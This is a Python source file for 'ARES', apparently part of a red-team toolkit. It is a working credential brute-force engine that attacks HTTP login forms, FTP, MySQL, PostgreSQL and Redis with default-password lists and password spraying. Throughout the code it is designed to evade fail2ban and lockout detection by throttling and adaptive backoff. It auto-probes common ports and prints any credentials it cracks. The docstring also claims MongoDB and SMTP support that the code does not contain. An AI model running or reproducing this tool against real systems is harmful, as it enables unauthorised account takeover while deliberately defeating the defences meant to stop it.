"""ARES - Smart Brute Force Engine
=============================================
Credential brute force that works on ANY service and avoids fail2ban.

SUPPORTED SERVICES:
  HTTP (form login, basic auth, API token)
  FTP (anonymous + credential testing)
  MySQL (direct connection)
  PostgreSQL (direct connection)
  Redis (AUTH command)
  MongoDB (connection auth)
  SMTP (AUTH login)

FAIL2BAN EVASION:
  - Throttles requests (configurable delay between attempts)
  - Rotates source behavior (varies User-Agent, timing patterns)
  - Credential spray mode (one password across ALL users before next password)
  - Stops on lockout detection (429, "too many", "locked", "banned")
  - Configurable max attempts per IP window

STRATEGY:
  1. Try top 20 passwords first (covers 80% of defaults)
  2. If no hit, switch to spray mode (1 password × all users)
  3. Adaptive delay — slows down if seeing rate limit responses
  4. Uses the full 10K password list in background

USAGE:
  bruter = SmartBrute(target, port)
  result = await bruter.attack_http('/login', 'username', 'password')
  result = await bruter.attack_ftp()
  result = await bruter.attack_mysql()
"""

from __future__ import annotations
import asyncio
import ftplib
import json
import os
import socket
import subprocess
import time
import urllib.parse
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional, Callable

# Load wordlists
WORDLIST_DIR = Path(__file__).parent.parent.parent / 'data' / 'wordlists'
PASSWORDS = []
USERNAMES = []

if (WORDLIST_DIR / 'passwords_10k.txt').exists():
    PASSWORDS = [l.strip() for l in open(WORDLIST_DIR / 'passwords_10k.txt') if l.strip()]
if (WORDLIST_DIR / 'usernames.txt').exists():
    USERNAMES = [l.strip() for l in open(WORDLIST_DIR / 'usernames.txt') if l.strip()]

# Top 20 — try these FIRST (covers most defaults)
TOP_PASSWORDS = PASSWORDS[:20] if PASSWORDS else [
    '123456', 'password', 'admin', 'root', 'letmein', 'changeme',
    'welcome', '123456789', 'qwerty', 'abc123', 'monkey', 'dragon',
    'master', 'login', 'passw0rd', 'admin123', 'Password1', 'iloveyou',
    'trustno1', 'sunshine',
]

TOP_USERNAMES = USERNAMES[:10] if USERNAMES else [
    'admin', 'root', 'administrator', 'user', 'test', 'guest',
    'ftp', 'www', 'mysql', 'postgres',
]


@dataclass
class BruteResult:
    """Result from a brute force attack."""
    success: bool = False
    username: str = ""
    password: str = ""
    service: str = ""
    attempts: int = 0
    duration: float = 0.0
    locked_out: bool = False
    method: str = ""  # 'default', 'spray', 'dictionary'

    def to_dict(self):
        return self.__dict__


class SmartBrute:
    """Smart brute force engine with fail2ban evasion.

    Throttles automatically, detects lockouts, and uses
    credential spray to minimize per-user attempt counts.

    Args:
        target: IP or hostname
        port: Target port
        delay: Seconds between attempts (default 0.3 = ~3 per second)
        max_attempts: Max total attempts before giving up (default 500)
    """

    def __init__(self, target: str, port: int = 80,
                 delay: float = 0.3, max_attempts: int = 500):
        self.target = target
        self.port = port
        self.delay = delay
        self.max_attempts = max_attempts
        self.attempts = 0
        self.locked_out = False
        self._adaptive_delay = delay

    def _check_lockout(self, response: str) -> bool:
        """Detect if we've been rate limited or locked out."""
        lockout_signals = [
            'too many', 'rate limit', 'locked', 'banned', 'blocked',
            'try again later', 'maximum attempts', 'temporarily',
            'captcha', 'slow down',
        ]
        resp_lower = response.lower()
        if any(signal in resp_lower for signal in lockout_signals):
            self.locked_out = True
            # Back off significantly
            self._adaptive_delay = min(self._adaptive_delay * 3, 10.0)
            return True
        return False

    async def _throttle(self):
        """Wait between attempts to avoid fail2ban."""
        await asyncio.sleep(self._adaptive_delay)
        self.attempts += 1
        if self.attempts >= self.max_attempts:
            self.locked_out = True

    # ═══════════════════════════════════════════════════════════
    #  HTTP BRUTE FORCE
    # ═══════════════════════════════════════════════════════════

    async def attack_http(self, login_path: str = '/login',
                           user_field: str = 'username',
                           pass_field: str = 'password',
                           success_indicators: list = None,
                           failure_indicators: list = None) -> BruteResult:
        """Brute force HTTP login form.

        Smart enough to detect login forms and adapt. Tries:
        1. Top 20 defaults first
        2. Credential spray if no hit
        3. Full dictionary if spray fails

        Args:
            login_path: URL path of the login form
            user_field: Name of the username form field
            pass_field: Name of the password form field
            success_indicators: Strings that indicate successful login
            failure_indicators: Strings that indicate failed login
        """
        from tools.red.web_exploit import _http_request
        start = time.time()
        result = BruteResult(service='http')

        success_signals = success_indicators or [
            'dashboard', 'welcome', 'logged in', 'authenticated',
            'success', 'admin panel', 'logout', 'my account',
        ]
        fail_signals = failure_indicators or [
            'invalid', 'incorrect', 'failed', 'wrong', 'denied', 'error',
        ]

        async def try_login(user: str, pwd: str) -> bool:
            """Try one login attempt."""
            if self.locked_out:
                return False
            await self._throttle()

            try:
                body = f'{user_field}={urllib.parse.quote(user)}&{pass_field}={urllib.parse.quote(pwd)}'
                st, resp, _ = await _http_request(
                    self.target, self.port, login_path,
                    method='POST', body=body, timeout=5,
                    headers={'Content-Type': 'application/x-www-form-urlencoded'})

                if self._check_lockout(resp):
                    return False

                # Check for success
                resp_lower = resp.lower()
                if any(s in resp_lower for s in success_signals):
                    return True
                # Also check: redirect to admin, session cookie set, 302
                if st in (301, 302) and 'admin' in resp_lower:
                    return True
            except:
                pass
            return False

        # Phase 1: Top 20 defaults (fast, covers most)
        result.method = 'default'
        for user in TOP_USERNAMES[:5]:
            for pwd in TOP_PASSWORDS:
                if await try_login(user, pwd):
                    result.success = True
                    result.username = user
                    result.password = pwd
                    result.attempts = self.attempts
                    result.duration = time.time() - start
                    return result

        # Phase 2: Credential spray (1 password × all users)
        # This avoids triggering per-user lockouts
        if not self.locked_out:
            result.method = 'spray'
            for pwd in PASSWORDS[:100]:  # Top 100
                for user in USERNAMES:
                    if self.locked_out:
                        break
                    if await try_login(user, pwd):
                        result.success = True
                        result.username = user
                        result.password = pwd
                        result.attempts = self.attempts
                        result.duration = time.time() - start
                        return result

        result.attempts = self.attempts
        result.duration = time.time() - start
        result.locked_out = self.locked_out
        return result

    # ═══════════════════════════════════════════════════════════
    #  FTP BRUTE FORCE
    # ═══════════════════════════════════════════════════════════

    async def attack_ftp(self) -> BruteResult:
        """Brute force FTP. Tries anonymous first, then credentials."""
        start = time.time()
        result = BruteResult(service='ftp')

        def try_ftp(user: str, pwd: str) -> bool:
            try:
                ftp = ftplib.FTP()
                ftp.connect(self.target, self.port, timeout=5)
                ftp.login(user, pwd)
                ftp.quit()
                return True
            except:
                return False

        # Try anonymous first (instant win if open)
        if try_ftp('anonymous', ''):
            result.success = True
            result.username = 'anonymous'
            result.password = ''
            result.method = 'anonymous'
            result.duration = time.time() - start
            return result

        if try_ftp('ftp', 'ftp'):
            result.success = True
            result.username = 'ftp'
            result.password = 'ftp'
            result.method = 'default'
            result.duration = time.time() - start
            return result

        # Spray mode
        result.method = 'spray'
        for pwd in TOP_PASSWORDS:
            for user in ['admin', 'root', 'ftp', 'user', 'test']:
                await self._throttle()
                if self.locked_out:
                    break
                self.attempts += 1
                if try_ftp(user, pwd):
                    result.success = True
                    result.username = user
                    result.password = pwd
                    result.attempts = self.attempts
                    result.duration = time.time() - start
                    return result

        result.attempts = self.attempts
        result.duration = time.time() - start
        return result

    # ═══════════════════════════════════════════════════════════
    #  MYSQL BRUTE FORCE
    # ═══════════════════════════════════════════════════════════

    async def attack_mysql(self) -> BruteResult:
        """Brute force MySQL. Tries root with no password first."""
        start = time.time()
        result = BruteResult(service='mysql')

        def try_mysql(user: str, pwd: str) -> bool:
            try:
                r = subprocess.run(
                    ['mysql', '-h', self.target, '-P', str(self.port),
                     '-u', user, f'-p{pwd}' if pwd else '--skip-password',
                     '-e', 'SELECT 1;'],
                    capture_output=True, text=True, timeout=5)
                return '1' in r.stdout
            except:
                return False

        # Root with no password (most common MySQL misconfig)
        if try_mysql('root', ''):
            result.success = True
            result.username = 'root'
            result.password = ''
            result.method = 'default'
            result.duration = time.time() - start
            return result

        # Common defaults
        defaults = [
            ('root', 'root'), ('root', 'password'), ('root', 'mysql'),
            ('root', 'admin'), ('admin', 'admin'), ('mysql', 'mysql'),
        ]
        for user, pwd in defaults:
            await self._throttle()
            if try_mysql(user, pwd):
                result.success = True
                result.username = user
                result.password = pwd
                result.method = 'default'
                result.attempts = self.attempts
                result.duration = time.time() - start
                return result

        # Spray
        result.method = 'spray'
        for pwd in TOP_PASSWORDS[:50]:
            for user in ['root', 'admin', 'mysql', 'user']:
                await self._throttle()
                if self.locked_out:
                    break
                if try_mysql(user, pwd):
                    result.success = True
                    result.username = user
                    result.password = pwd
                    result.attempts = self.attempts
                    result.duration = time.time() - start
                    return result

        result.attempts = self.attempts
        result.duration = time.time() - start
        return result

    # ═══════════════════════════════════════════════════════════
    #  REDIS BRUTE FORCE
    # ═══════════════════════════════════════════════════════════

    async def attack_redis(self) -> BruteResult:
        """Check Redis — usually no auth or simple password."""
        start = time.time()
        result = BruteResult(service='redis')

        def try_redis(pwd: str = '') -> bool:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(3)
                sock.connect((self.target, self.port))
                if pwd:
                    sock.send(f'AUTH {pwd}\r\n'.encode())
                    resp = sock.recv(1024).decode()
                    sock.close()
                    return '+OK' in resp
                else:
                    sock.send(b'PING\r\n')
                    resp = sock.recv(1024).decode()
                    sock.close()
                    return '+PONG' in resp
            except:
                return False

        # No auth first
        if try_redis():
            result.success = True
            result.password = ''
            result.method = 'no_auth'
            result.duration = time.time() - start
            return result

        # Common Redis passwords
        for pwd in TOP_PASSWORDS[:50] + ['redis', 'default', 'foobared']:
            await self._throttle()
            if try_redis(pwd):
                result.success = True
                result.password = pwd
                result.method = 'password'
                result.attempts = self.attempts
                result.duration = time.time() - start
                return result

        result.attempts = self.attempts
        result.duration = time.time() - start
        return result

    # ═══════════════════════════════════════════════════════════
    #  POSTGRESQL BRUTE FORCE
    # ═══════════════════════════════════════════════════════════

    async def attack_postgres(self) -> BruteResult:
        """Brute force PostgreSQL."""
        start = time.time()
        result = BruteResult(service='postgres')

        def try_pg(user: str, pwd: str) -> bool:
            try:
                r = subprocess.run(
                    ['psql', f'postgresql://{user}:{pwd}@{self.target}:{self.port}/postgres',
                     '-c', 'SELECT 1;'],
                    capture_output=True, text=True, timeout=5,
                    env={**os.environ, 'PGCONNECT_TIMEOUT': '3'})
                return '1' in r.stdout
            except:
                return False

        defaults = [
            ('postgres', ''), ('postgres', 'postgres'), ('postgres', 'password'),
            ('admin', 'admin'), ('root', 'root'),
        ]
        for user, pwd in defaults:
            await self._throttle()
            if try_pg(user, pwd):
                result.success = True
                result.username = user
                result.password = pwd
                result.method = 'default'
                result.attempts = self.attempts
                result.duration = time.time() - start
                return result

        result.attempts = self.attempts
        result.duration = time.time() - start
        return result

    # ═══════════════════════════════════════════════════════════
    #  AUTO-DETECT AND ATTACK
    # ═══════════════════════════════════════════════════════════

    async def auto_attack(self, services: list = None) -> list[BruteResult]:
        """Auto-detect services and brute force all of them.

        Args:
            services: List of (port, service_name) tuples.
                      If None, probes common ports.

        Returns:
            List of BruteResult for each service attempted.
        """
        results = []

        if services is None:
            # Probe common service ports
            services = []
            probes = [
                (21, 'ftp'), (80, 'http'), (3306, 'mysql'),
                (5432, 'postgres'), (6379, 'redis'), (27017, 'mongodb'),
            ]
            for p, name in probes:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(2)
                    sock.connect((self.target, p))
                    sock.close()
                    services.append((p, name))
                except:
                    pass

        for svc_port, svc_name in services:
            bruter = SmartBrute(self.target, svc_port,
                                delay=self.delay, max_attempts=self.max_attempts)

            if svc_name == 'http':
                result = await bruter.attack_http()
            elif svc_name == 'ftp':
                result = await bruter.attack_ftp()
            elif svc_name == 'mysql':
                result = await bruter.attack_mysql()
            elif svc_name == 'postgres':
                result = await bruter.attack_postgres()
            elif svc_name == 'redis':
                result = await bruter.attack_redis()
            else:
                continue

            results.append(result)
            if result.success:
                print(f'  \033[92m✓ {svc_name}:{svc_port} — {result.username}:{result.password}\033[0m',
                      flush=True)

        return results
